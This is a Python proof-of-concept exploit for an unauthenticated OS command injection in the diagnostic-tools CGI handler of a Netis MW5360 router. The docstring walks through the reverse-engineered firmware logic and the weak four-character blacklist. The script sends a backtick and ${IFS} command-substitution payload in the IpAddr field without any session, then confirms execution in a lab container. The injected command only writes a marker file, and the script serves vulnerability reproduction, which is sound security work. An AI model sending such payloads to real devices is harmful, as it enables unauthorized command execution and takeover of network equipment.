#!/usr/bin/env python3
"""VULN-mw5360-01 - Netis Systems MW5360 V1.0.1.7563 unauthenticated OS command
injection in the diagnostic-tools setter (CWE-78).

Vendor /bin/netis.cgi (MIPS32-LE) is dispatched by boa on the basename of
argv[0].  POST /cgi-bin/skk_set.cgi -> skk_set (0x419790) -> loop_set
(0x4193b4), which walks the setter table at 0x43b2a0 (20-byte entries
{name, fn, fn2, ...}) and calls entry.fn(params, entry.name) whenever a
request field whose name equals entry.name is present.

Entry 57 of that table is:

    {"tools_set", setTools (0x41458c), 0, 0, 0}

setTools reads three form fields (get_form_value @0x407728):

    tools_set   atoi() must be non-zero, else return 126
    IpAddr      0x427884            \
    type        0x42788c -> 1 ping / 2 traceroute

It then loops over every byte of IpAddr and rejects only four characters:

    0x20 ' '   0x7c '|'   0x3b ';'   0x26 '&'

If none of those appear, it builds a shell command with sprintf and hands it
to system() (0x429ca0):

    0x4278a4  "ping -c 4 -s 56 %s -W 1000 > %s &"        (type == 1)
    0x4278c8  "traceroute -I -m 20 %s > %s &"            (type == 2)
    0x4278e8  "rltraceroute6 -I -m 20 %s > %s &"         (type == 2, v6 host)

The four-character blacklist does not cover shell command substitution
(backtick / $(...)), nor newline, so the value of IpAddr is evaluated as
shell code.  A space (needed for `echo PWNED`) is produced with ${IFS},
which is not filtered.

Authentication: skk_set.cgi is table entry flags=1.  IGD_GetCgiHandler
(0x407900) still returns the handler without a session when the default MIB
says so (pMib+0xbe != 1 or pMib+0xe1 == 0); in the vendor default MIB of this
image that condition holds, so no Cookie/session is needed.  The PoC never
sends one and asserts routerState's login_flag is "0".

Checks (all must hold for PASS):
  1. baseline: the marker file does not exist in the container;
  2. no session is used, and skk_get routerState reports login_flag=0;
  3. control: a benign IpAddr=127.0.0.1 creates no marker;
  4. control: a value that carries a blacklisted ';' creates no marker
     (the filter rejects it - shows the filter is really evaluated);
  5. trigger: IpAddr = `echo${IFS}PWNED_<nonce}>/tmp/mk_<nonce>` (backtick,
     no blacklisted byte) makes the file appear with the expected content.

Observation inside the lab container uses `docker exec` (the image publishes
only 80/tcp); that is a lab helper, documented in the report.

Usage:
    python3 poc/vuln-mw5360-01-cmdinj-settools.py --target http://127.0.0.1:56201
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-01-cmdinj-settools.py --target 127.0.0.1 --port 56201
"""
import argparse
import os
import subprocess
import sys
import time
import traceback
import urllib.error
import urllib.parse
import urllib.request

STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
SET_PATH = "/cgi-bin/skk_set.cgi"


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=10):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, f"<request failed: {e}>"


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, f"docker ps failed: {e}"
    for line in r.stdout.splitlines():
        if f":{port}->" in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    """Run a shell command inside the container (lab observation helper)."""
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, text=True, timeout=15)
        return r.returncode, (r.stdout or "") + (r.stderr or "")
    except Exception as e:
        return 1, f"docker exec failed: {e}"


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print(f"REPRO_VERDICT: {verdict} {evidence}")
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def post_skk_set(base, fields):
    """POST urlencoded fields to skk_set.cgi (no Cookie header is ever added)."""
    payload = urllib.parse.urlencode(fields).encode()
    return http_request(
        f"{base}{SET_PATH}",
        method="POST",
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        data=payload,
    )


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None, help="lab docker container name (auto-detected)")
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = f"http://{host}:{port}"
    n = nonce()
    print(f"target={base} nonce={n or '-'}")

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print(f"[FAIL] find container for port {port}: {why}")
            finish("UNVERIFIED", f"cannot locate lab container publishing port {port}: {why}")
    print(f"container={container}")

    # unique marker per run so a stale file from an earlier run cannot satisfy the check
    tag = (n or "nononce").replace("-", "_")
    marker = f"/tmp/mk_{tag}"
    marker_content = f"PWNED_{tag}"

    checks = Checks()

    # --- 1. baseline ---------------------------------------------------------
    rc, out = dexe(container, f"if [ -e {marker} ]; then echo EXISTS; else echo ABSENT; fi")
    checks.add("baseline: marker file is absent", "ABSENT" in out, f"out={out.strip()!r}")

    # --- 2. no session (login_flag=0) ---------------------------------------
    st, body = http_request(f"{base}{STATE_QUERY}")
    lf = "?"
    import re
    m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
    if m:
        lf = m.group(1)
    checks.add("unauthenticated: routerState login_flag=0 (no Cookie sent)",
               st == 200 and lf == "0", f"HTTP {st} login_flag={lf}")

    # --- 3. control: benign value -------------------------------------------
    st, body = post_skk_set(base, {
        "tools_set": "1", "type": "1", "IpAddr": "127.0.0.1",
        "app": "diagnostic", "wl_link": "0",
    })
    time.sleep(0.5)
    rc, out = dexe(container, f"if [ -e {marker} ]; then echo EXISTS; else echo ABSENT; fi")
    checks.add("control: benign IpAddr=127.0.0.1 creates no marker",
               "ABSENT" in out, f"HTTP {st} body={body.strip()[:40]!r} out={out.strip()!r}")

    # --- 4. control: blacklisted ';' is filtered -----------------------------
    filt = f"127.0.0.1;echo${{IFS}}X>{marker}"
    st, body = post_skk_set(base, {
        "tools_set": "1", "type": "1", "IpAddr": filt,
        "app": "diagnostic", "wl_link": "0",
    })
    time.sleep(0.5)
    rc, out = dexe(container, f"if [ -e {marker} ]; then echo EXISTS; else echo ABSENT; fi")
    checks.add("control: value containing ';' is rejected by the filter (no marker)",
               "ABSENT" in out, f"payload={filt!r} HTTP {st} out={out.strip()!r}")

    # --- 5. trigger: backtick command substitution ---------------------------
    payload = f"`echo${{IFS}}{marker_content}>{marker}`"
    st, body = post_skk_set(base, {
        "tools_set": "1", "type": "1", "IpAddr": payload,
        "app": "diagnostic", "wl_link": "0",
    })
    print(f"trigger: POST {SET_PATH} IpAddr={payload!r} -> HTTP {st} body={body.strip()[:60]!r}")
    content = ""
    for _ in range(10):
        rc, out = dexe(container, f"cat {marker} 2>/dev/null")
        content = out
        if marker_content in content:
            break
        time.sleep(0.3)
    checks.add("trigger: OS command executed - marker written with expected content",
               marker_content in content, f"marker={marker} content={content.strip()[:80]!r}")

    if args.json:
        import json
        print(json.dumps({"checks": checks.items, "container": container}, ensure_ascii=False, indent=2))

    ev = (f"unauth POST {SET_PATH} tools_set=1&type=1 with "
          f"IpAddr=`echo${{IFS}}{marker_content}>{marker}` executed via system(): "
          f"marker {marker} contains {content.strip()[:60]!r}; controls "
          f"(127.0.0.1 and ';'-payload) created nothing; login_flag=0")
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", f"PoC 异常: {type(e).__name__}: {e}")
